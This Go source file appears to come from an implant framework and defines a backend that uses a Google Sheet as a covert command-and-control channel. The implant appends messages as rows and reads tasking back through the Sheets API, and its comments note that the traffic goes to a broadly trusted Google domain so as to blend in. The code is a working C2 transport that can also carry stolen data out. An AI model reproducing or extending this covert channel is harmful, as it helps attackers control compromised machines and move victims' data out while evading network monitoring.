package lots

import (
	"context"
	"net/http"
	"net/url"
	"strings"
)

// SheetsBackend relays messages through a Google Sheet using the Sheets v4 API.
// Post appends a row (values:append); Read fetches the range (values:get) and
// returns every non-empty cell as a message. Traffic goes to
// sheets.googleapis.com — a broadly trusted destination.
//
// Auth is an OAuth2 bearer token with the spreadsheets scope. Rest-gaps: the
// implant does not run the OAuth flow or refresh the token (operator provisions
// a valid access token); read is not incremental (the Channel/Beacon dedup
// layer prevents reprocessing); rows are appended, never cleaned up.
type SheetsBackend struct {
	Token         string       // OAuth2 access token (spreadsheets scope)
	SpreadsheetID string       // target spreadsheet ID
	Range         string       // A1 range for read/append (default "A:A")
	BaseURL       string       // API base (default https://sheets.googleapis.com/v4/spreadsheets)
	HTTPClient    *http.Client // optional; defaults to the uTLS client
}

// NewSheetsBackend builds a Sheets backend for a spreadsheet ID.
func NewSheetsBackend(token, spreadsheetID string) *SheetsBackend {
	return &SheetsBackend{
		Token:         token,
		SpreadsheetID: spreadsheetID,
		Range:         "A:A",
		BaseURL:       "https://sheets.googleapis.com/v4/spreadsheets",
	}
}

func (s *SheetsBackend) Name() string { return "sheets:" + s.SpreadsheetID }

func (s *SheetsBackend) client() *http.Client { return clientFor(s.HTTPClient, s.BaseURL) }

func (s *SheetsBackend) rng() string {
	if s.Range == "" {
		return "A:A"
	}
	return s.Range
}

func (s *SheetsBackend) Post(ctx context.Context, content string) error {
	rng := url.PathEscape(s.rng())
	u := s.BaseURL + "/" + url.PathEscape(s.SpreadsheetID) + "/values/" + rng + ":append?valueInputOption=RAW"
	body := map[string]any{"values": [][]string{{content}}}
	return doJSON(ctx, s.client(), http.MethodPost, u, bearer(s.Token, nil), body, nil)
}

func (s *SheetsBackend) Read(ctx context.Context) ([]string, error) {
	rng := url.PathEscape(s.rng())
	u := s.BaseURL + "/" + url.PathEscape(s.SpreadsheetID) + "/values/" + rng
	var resp struct {
		Values [][]string `json:"values"`
	}
	if err := doJSON(ctx, s.client(), http.MethodGet, u, bearer(s.Token, nil), nil, &resp); err != nil {
		return nil, err
	}
	var out []string
	for _, row := range resp.Values {
		for _, cell := range row {
			if strings.TrimSpace(cell) != "" {
				out = append(out, cell)
			}
		}
	}
	return out, nil
}
